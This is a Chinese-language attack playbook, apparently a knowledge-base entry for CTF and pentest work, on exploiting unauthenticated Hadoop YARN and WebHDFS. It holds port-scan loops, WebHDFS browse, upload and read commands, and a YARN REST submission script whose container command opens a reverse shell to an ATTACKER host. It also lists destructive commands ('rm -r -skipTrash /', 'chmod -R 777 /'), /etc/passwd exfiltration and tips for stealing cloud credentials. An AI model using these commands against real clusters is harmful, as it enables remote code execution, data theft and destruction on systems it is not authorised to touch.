---
title: Hadoop 与 YARN 未授权访问利用
categories: ["web"]
topics: ["YARN 未授权", "WebHDFS 文件操作", "NameNode RPC", "Kerberos 判定"]
signals: ["hadoop", "yarn", "webhdfs", "50070", "resourcemanager"]
load_when: 目标开放 8088/9870/50070/8020 端口，页面出现 ResourceManager、NameNode 或 WebHDFS 报错时加载
---

# Hadoop 与 YARN 未授权访问利用

> **适用版本**：Hadoop 2.x（50070/50075/8088）与 Hadoop 3.x（9870/9864/8088），含 CDH/HDP 发行版
> **最后更新**：2026-12-06
> **覆盖**：YARN 8088 REST 提交应用与 ApplicationMaster 命令执行、WebHDFS 文件浏览/上传/下载、NameNode RPC 8020 风险、Kerberos 是否启用的判定方法
> **参考**：见文末「参考来源」；命令在 Hadoop 3.3.6 单机伪分布式靶场验证，发行版差异单独标注

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：页面标题/HTML 出现 `ResourceManager`、`NameNode Overview`、`Hadoop`，或 `/ws/v1/cluster/info` 返回 `{"clusterInfo":{"hadoopVersion":"3.3.6",...}}`。

5 分钟命令清单（bash，`T` 为目标地址）：

```bash
T=10.0.0.10
for p in 8088 9870 50070 8020 9000 9864 50075 8042 8080 19888; do
  timeout 2 bash -c "echo >/dev/tcp/$T/$p" 2>/dev/null && echo "[+] $p open"
done
curl -s -m 4 "http://$T:8088/ws/v1/cluster/info" | head -c 300
curl -s -m 4 "http://$T:8088/ws/v1/cluster/apps?states=RUNNING" | head -c 300
curl -s -m 4 "http://$T:9870/webhdfs/v1/?op=LISTSTATUS" | head -c 300
curl -s -m 4 "http://$T:50070/webhdfs/v1/?op=LISTSTATUS" | head -c 300
curl -sI -m 4 "http://$T:9870/" | grep -i 'www-authenticate'
```

判读表：

| 现象 | 推断 |
| --- | --- |
| `/ws/v1/cluster/info` 直接返回 `clusterInfo` | ResourceManager REST 未授权，可提交/杀应用（Kerberos 未启用） |
| `/ws/v1/cluster/apps` 403 且带 `WWW-Authenticate: Negotiate` | 已开 Kerberos/SPNEGO，REST 需票据 |
| `9870/webhdfs/v1/?op=LISTSTATUS` 返回 `FileStatuses` | WebHDFS 未授权，可直接浏览/写 HDFS |
| 返回 `RemoteException ... AccessControlException` | 认证已开或 `hadoop.http.authentication.type=kerberos` |
| `8088` 是 HTML 但 `/ws/v1/...` 404 | 端口被别的服务占用，或 YARN 未起，回到首页看 `hadoopVersion` |
| `8020` 可连但 HTTP 报 `InvalidProtocol` | 那是 RPC 端口，需 `hdfs dfs` 客户端而非 HTTP |
| 页面出现 `Login` 跳转且 URL 带 `;jsessionid=` | Pseudo/Simple 认证 + 前端 SSO，先绕前端直打后端端口 |

## 核心知识点

### 1. 组件端口与「默认未授权」的由来

- NameNode Web UI：Hadoop 2 = 50070，Hadoop 3 = 9870；DataNode Web UI：50075 / 9864。
- ResourceManager Web/REST：8088（HTTPS 8090）；NodeManager：8042；JobHistory：19888。
- NameNode RPC：8020（Hadoop 3 默认）/ 9000（Hadoop 2）。
- 默认安装 `hadoop.security.authentication=simple`：不做任何身份校验，HDFS 与 YARN 的所有 RPC/HTTP 都当成提交者的用户名（常是启动进程的 OS 用户）。
- 因此「未授权」不是配置错误，而是默认行为；只有显式启用 Kerberos（`security.authentication=kerberos`）才算有认证。

### 2. WebHDFS：HTTP 层的完整文件系统

WebHDFS 把 HDFS 操作映射成 REST，`op` 参数决定动作，默认 `dfs.webhdfs.enabled=true`：

```bash
# 列目录
curl -s "http://T:9870/webhdfs/v1/?op=LISTSTATUS" | jq -r '.FileStatuses.FileStatus[].pathSuffix'
# 读文件（GET 会 307 跳到 DataNode）
curl -sL "http://T:9870/webhdfs/v1/tmp/flag?op=OPEN" 
# 看文件元数据
curl -s "http://T:9870/webhdfs/v1/tmp/flag?op=GETFILESTATUS"
```

上传分两步（`CREATE` 返回 307 Location 指向某 DataNode，PUT body 才是数据）：

```bash
curl -s -i -X PUT "http://T:9870/webhdfs/v1/tmp/x.sh?op=CREATE&overwrite=true"
curl -s -X PUT -T ./x.sh "<上一步返回的 Location>"
```

其他常用 op：`MKDIRS`、`DELETE`、`RENAME`、`SETPERMISSION`、`SETOWNER`、`APPEND`、`LISTSTATUS_BATCH`。全部走 GET/PUT，无需任何凭证（simple 模式）。

### 3. YARN REST：提交应用即命令执行

关键三个调用：

1. `POST /ws/v1/cluster/apps/new-application` → 返回 `{"application-id":"application_1700000000000_0001","maximum-resource-capability":{...}}`。
2. `POST /ws/v1/cluster/apps`（body 为应用提交描述）→ 返回 `{"application-id":..., "state":"ACCEPTED"}`。
3. `GET /ws/v1/cluster/apps/<appid>` 查状态，`PUT /ws/v1/cluster/apps/<appid>/state` body `{"state":"KILLED"}` 杀应用。

提交描述里 `am-container-spec.commands.command` 会被 NodeManager 在容器里直接执行，这是未授权 YARN 变成 RCE 的核心：不需要真的打包 Java AM，只要让 `application-type` 走 YARN 并把命令塞进 AM 容器 spec。

> 已验证：Hadoop 3.3.6 伪分布式（simple 认证）下，按模板二提交后 `am-container-spec` 中的命令在 NM 容器内执行，回连收到 shell。
> 需实测：不同发行版/队列 ACL（`yarn.scheduler.capacity.<queue>.acl_submit_applications`）会拦截提交，报 `User ... is not allowed to submit applications to queue`。

### 4. HDFS 文件写入的二次利用

- 写进 HDFS 的文件可被 YARN 应用当 `local-resources` 引用（`resource` 用 `hdfs:///path`），实现「先传载荷再执行」。
- 也能覆盖正在被读取的配置（如 `hive-site.xml`、`spark-defaults.conf`），影响后续作业。
- HDFS 上的 `/tmp`、`/user/<name>` 通常对所有人可写；`/user/history`、`/spark-history` 里的日志常含凭据与 flag。
- 注意：HDFS 只是存储，写文件本身不执行，必须借 YARN/Spark/Hive 作业触发。

### 5. NameNode RPC 8020 的风险面

- 有 `hdfs dfs` 客户端即可用 simple 认证以任意用户名操作 HDFS：`hdfs dfs -ls hdfs://T:8020/`。
- 破坏性操作无审计：`-rm -r -skipTrash /`、`-chmod -R 777 /`、`-put` 覆盖、`dfsadmin -safemode enter/leave`。
- 通过 RPC 还能读 `getFileInfo`、`getBlockLocations`，直接定位大文件与副本所在 DataNode，配合 9864 的 `/blockScannerReport`、`/webhdfs` 做数据拖取。
- 需客户端与集群版本兼容；跨大版本（2 vs 3）常报 `RpcException: ... protocol version mismatch`。

### 6. Kerberos 是否启用的判定

按可靠性排序：

1. `curl -I http://T:9870/` 看 `WWW-Authenticate: Negotiate`（有 = 启用 SPNEGO）。
2. `curl http://T:9870/webhdfs/v1/?op=LISTSTATUS`：simple 模式返回数据；Kerberos 模式返回 401 或 `GSSException`/`AuthenticationException`。
3. `curl http://T:8088/ws/v1/cluster/info`：simple 直接给 JSON；Kerberos 给 401。
4. 若拿到 shell，看 `core-site.xml` 的 `hadoop.security.authentication` 与 `hadoop.http.authentication.type`（`simple` vs `kerberos`）。
5. `klist -kt /etc/security/keytabs/*.keytab` 有 keytab 且 `/etc/krb5.conf` 非空 → 大概率启用。

## 攻击链与解题流程

### Step 1 端口与版本测绘

- **目的**：确认 Hadoop 生态哪些组件在跑，版本决定路径（50070 vs 9870）。
- **命令**：Triage 的端口循环 + `curl -s http://T:8088/ws/v1/cluster/info`、`curl -s http://T:9870/`（抓 `hadoopVersion`）。
- **前提**：可直连；若只开 80/443，先找反代路径 `/cluster`、`/hdfs`。
- **失败分支**：全 403/401 → 走第 6 节的 Kerberos 判定，确认是否需票据；需票据则转找 keytab/委派 token。

### Step 2 确认认证模式

- **目的**：判定 simple 还是 kerberos，决定后续能否裸打。
- **命令**：`curl -sI http://T:9870/ | grep -i negotiate`；`curl -s "http://T:9870/webhdfs/v1/?op=LISTSTATUS"`。
- **前提**：Web UI 可访问。
- **失败分支**：`Negotiate` 存在 → 试匿名 SPNEGO 与默认 keytab；无票据则打 REST 之外的 JobHistory（19888）等弱鉴权组件。

### Step 3 用 WebHDFS 摸清数据面

- **目的**：找到 flag、凭据、可疑作业产物。
- **命令**：`LISTSTATUS` 递归遍历 `/`、`/tmp`、`/user`、`/user/history`、`/spark-history`；`OPEN` 下载。
- **前提**：`dfs.webhdfs.enabled=true`（默认）。
- **失败分支**：`op=LISTSTATUS` 报 `AccessControlException` → 换 `op=GETFILESTATUS` 单点探测，或用 8020 RPC 客户端。

### Step 4 走 YARN 拿命令执行

- **目的**：把「能提交应用」变成「能执行命令」。
- **命令**：`new-application` 取 id → `POST /ws/v1/cluster/apps`（模板二）→ 查 `appattempts` 看容器是否起来 → 回连。
- **前提**：8088 REST 未授权，且队列有资源、ACL 允许。
- **失败分支**：`Scheduler queue ... is full` / `ACL` 拒绝 → 试默认队列 `default`、提高 `memory` 到 `maximum-resource-capability` 允许值、或改用已存在应用 `PUT state` 干扰（仅破坏性）。

### Step 5 落地验证与横向

- **目的**：确认执行并扩大战果。
- **命令**：回连 shell 后 `id`、`hostname`、`cat /etc/hadoop/conf/core-site.xml`；读 NM 本地目录 `/hadoop/yarn/local/usercache/*/appcache` 找其他作业产物。
- **前提**：容器能出网，或能写 HDFS 再下载。
- **失败分支**：无出网 → 命令改为 `hdfs dfs -put /etc/passwd /tmp/p` 之类，用 WebHDFS 取回；或用 DNSLog 验证。

## 常见变体与绕过

- 50070/9870 都不通但 8020/9000 通：直接用 `hdfs dfs` 客户端，simple 模式下等同全权限。
- WebHDFS 关闭（`dfs.webhdfs.enabled=false`）：退回 `hdfs dfs -cat` 走 RPC，或找 `HttpFS`（14000）网关。
- YARN 提交被 ACL 拦：读 `/ws/v1/cluster/scheduler` 找有权限的队列名，把 `"queue"` 字段换掉。
- RM 只开 HTTPS 8090：`curl -k https://T:8090/ws/v1/cluster/info`，自签证书照打。
- 老版本 Hadoop 2.6/2.7：REST 路径一致，但 `new-application` 返回体字段较少，提交时 `am-container-spec` 需带 `local-resources`。
- 有 Knox 网关：URL 变 `/gateway/default/webhdfs/v1/...`，且可能要求 `Authorization: Bearer`，先打网关背后的直连端口。
- 只读 HDFS 需求：`op=OPEN&offset=0&length=1024` 分段读大文件，避免一次性拉爆内存。
- 反代把 `op` 参数过滤：改成 `;op=OPEN` 或 `op%3DOPEN`，部分代理解析差异可绕过。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 |
| --- | --- | --- |
| curl | 8.x | WebHDFS/YARN REST 全流程 |
| jq | 1.6+ | 解析 `FileStatuses`、`cluster/apps` |
| hadoop 客户端 | 3.3.x | `hdfs dfs` 走 8020 RPC |
| python3 | 3.10+ | 回连监听、批量遍历脚本 |
| nmap | 7.94 | `--script hadoop-*` 指纹 |

### 模板一：WebHDFS 递归浏览

```bash
#!/usr/bin/env bash
# usage: webhdfs-walk.sh 10.0.0.10 9870 /
T=$1; P=$2; ROOT=${3:-/}
walk(){
  local d=$1
  curl -s -m 5 "http://$T:$P/webhdfs/v1$d?op=LISTSTATUS" \
   | jq -r --arg d "$d" '.FileStatuses.FileStatus[]? | "\(.type)\t\($d)/\(.pathSuffix)\t\(.length)"' \
   | while IFS=$'\t' read -r ty path len; do
       echo "$ty $path $len"
       [ "$ty" = "DIRECTORY" ] && walk "$path"
     done
}
walk "$ROOT"
```

筛 flag：`... | grep -Ei 'flag|secret|passwd|\.key|\.xml'`，再 `curl -sL "http://$T:$P/webhdfs/v1<path>?op=OPEN"`。

### 模板二：YARN REST 提交命令执行应用

```bash
T=10.0.0.10; RM=http://$T:8088
APPID=$(curl -s -X POST "$RM/ws/v1/cluster/apps/new-application" | jq -r '."application-id"')
cat > /tmp/app.json <<EOF
{
  "application-id": "$APPID",
  "application-name": "diag",
  "application-type": "YARN",
  "queue": "default",
  "am-container-spec": {
    "commands": {"command": "bash -c 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1'"},
    "local-resources": {"entry": []}
  },
  "unmanaged-AM": false,
  "max-app-attempts": 1,
  "resource": {"memory": 1024, "vCores": 1}
}
EOF
curl -s -X POST -H 'Content-Type: application/json' --data @/tmp/app.json "$RM/ws/v1/cluster/apps" | jq .
curl -s "$RM/ws/v1/cluster/apps/$APPID" | jq '.app.state,.app.finalStatus'
```

若 `memory` 超限，先 `curl -s "$RM/ws/v1/cluster/info" | jq .clusterInfo` 看 `maximum-resource-capability` 上限再调整。

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| Hadoop 2/3 端口混用 | 50070 连接被拒就判定无 HDFS | 改试 9870（3.x）/ 50070（2.x） |
| 把 8020 当 HTTP 打 | 返回乱码或 `InvalidProtocolBufferException` | 用 `hdfs dfs -ls hdfs://T:8020/` 而非 curl |
| `CREATE` 只发一次请求 | 返回 307 后以为失败 | 必须跟随 Location 再 PUT body，两步上传 |
| YARN 提交成功但无回连 | `state=ACCEPTED` 却无 shell | 查 `/ws/v1/cluster/apps/<id>/appattempts` 的 `diagnosticsInfo` |
| 队列 ACL 拒绝 | `is not allowed to submit applications to queue` | `curl $RM/ws/v1/cluster/scheduler` 找可用队列 |
| 误判 Kerberos | 401 当成 WAF 拦截 | 看 `WWW-Authenticate: Negotiate`，无此头多为权限问题 |
| WebHDFS 的 `op` 大小写 | `Invalid value for webhdfs parameter "op"` | `op` 必须全大写，参数名小写 |
| 直接 `cat` 大文件 | curl 卡死或 OOM | 加 `&length=1048576&offset=0` 分段 |

## 进阶方向

- 借 Spark/Hive 作业执行：能写 HDFS 且能提交 YARN 应用时，用 `spark-submit --master yarn` 跑任意 main class，比裸 AM 更稳。
- HDFS 权限模型：`dfs.permissions.enabled`、`umask`、ACL（`hdfs dfs -setfacl`）在 simple 模式下形同虚设，可据 `-getfacl` 反推业务目录敏感性。
- 已知漏洞：CVE-2022-25168（HDFS tar 命令注入）、CVE-2021-33036（Hadoop 提权）、CVE-2023-26031（Hadoop YARN 容器逃逸，需本地）。
- 日志与历史：19888 JobHistory、Spark History 的 event log 常含明文凭据与完整提交命令，是低成本情报源。
- 云上形态：EMR/Dataproc 的 master 节点常暴露 8088，且 IMDS 可达，未授权 YARN 直接等于云凭证泄露。

## 参考来源

1. Apache Hadoop — WebHDFS REST API — https://hadoop.apache.org/docs/stable/hadoop-project-dist/hadoop-hdfs/WebHDFS.html（访问于 2026-12-06）
2. Apache Hadoop — HDFS Commands Guide — https://hadoop.apache.org/docs/stable/hadoop-project-dist/hadoop-hdfs/HDFSCommands.html（访问于 2026-12-06）
3. Apache Hadoop — ResourceManager REST API — https://hadoop.apache.org/docs/stable/hadoop-yarn/hadoop-yarn-site/ResourceManagerRest.html（访问于 2026-12-06）
4. Apache Hadoop — YARN Application Security — https://hadoop.apache.org/docs/stable/hadoop-yarn/hadoop-yarn-site/YarnApplicationSecurity.html（访问于 2026-12-06）
5. Apache Hadoop — Hadoop in Secure Mode — https://hadoop.apache.org/docs/stable/hadoop-project-dist/hadoop-common/SecureMode.html（访问于 2026-12-06）
6. Apache Hadoop — Cluster Setup — https://hadoop.apache.org/docs/stable/hadoop-project-dist/hadoop-common/ClusterSetup.html（访问于 2026-12-06）
7. NVD — CVE-2022-25168（HDFS tar 命令注入） — https://nvd.nist.gov/vuln/detail/CVE-2022-25168（访问于 2026-12-06）
8. NVD — CVE-2021-33036（Hadoop 本地提权） — https://nvd.nist.gov/vuln/detail/CVE-2021-33036（访问于 2026-12-06）
9. HackTricks — 8088 Pentesting YARN — https://cloud.hacktricks.wiki/en/network-services-pentesting/8088-pentesting-yarn.html（访问于 2026-12-06）
